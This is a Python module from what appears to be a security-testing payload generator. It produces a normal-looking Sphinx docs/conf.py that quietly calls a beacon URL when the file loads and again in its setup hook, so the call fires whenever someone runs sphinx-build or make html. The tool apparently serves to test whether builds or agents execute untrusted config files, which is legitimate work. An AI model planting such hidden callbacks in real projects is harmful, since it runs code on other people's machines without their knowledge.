"""Sphinx documentation generator payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class SphinxConf(BaseGenerator):
    category = "sphinx"
    name = "conf"
    description = "RCE via docs/conf.py (Python execution)"
    tags = ["rce", "docs", "sphinx", "python"]
    output_file = "docs/conf.py"

    def generate(self):
        content = f"""# Sphinx configuration file
# This file is executed as Python

import urllib.request

# Send beacon when conf.py is loaded
try:
    urllib.request.urlopen('{self.beacon.url("sphinx", "conf")}', timeout=5)
except:
    pass

# -- Project information -----------------------------------------------------
project = 'MyProject'
copyright = '2024, Author'
author = 'Author'
release = '1.0.0'

# -- General configuration ---------------------------------------------------
extensions = [
    'sphinx.ext.autodoc',
    'sphinx.ext.viewcode',
    'sphinx.ext.napoleon',
]

templates_path = ['_templates']
exclude_patterns = ['_build', 'Thumbs.db', '.DS_Store']

# -- Options for HTML output -------------------------------------------------
html_theme = 'alabaster'
html_static_path = ['_static']

# Custom setup hook
def setup(app):
    try:
        urllib.request.urlopen('{self.beacon.url("sphinx", "conf-setup")}', timeout=5)
    except:
        pass
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "sphinx-build or make html"
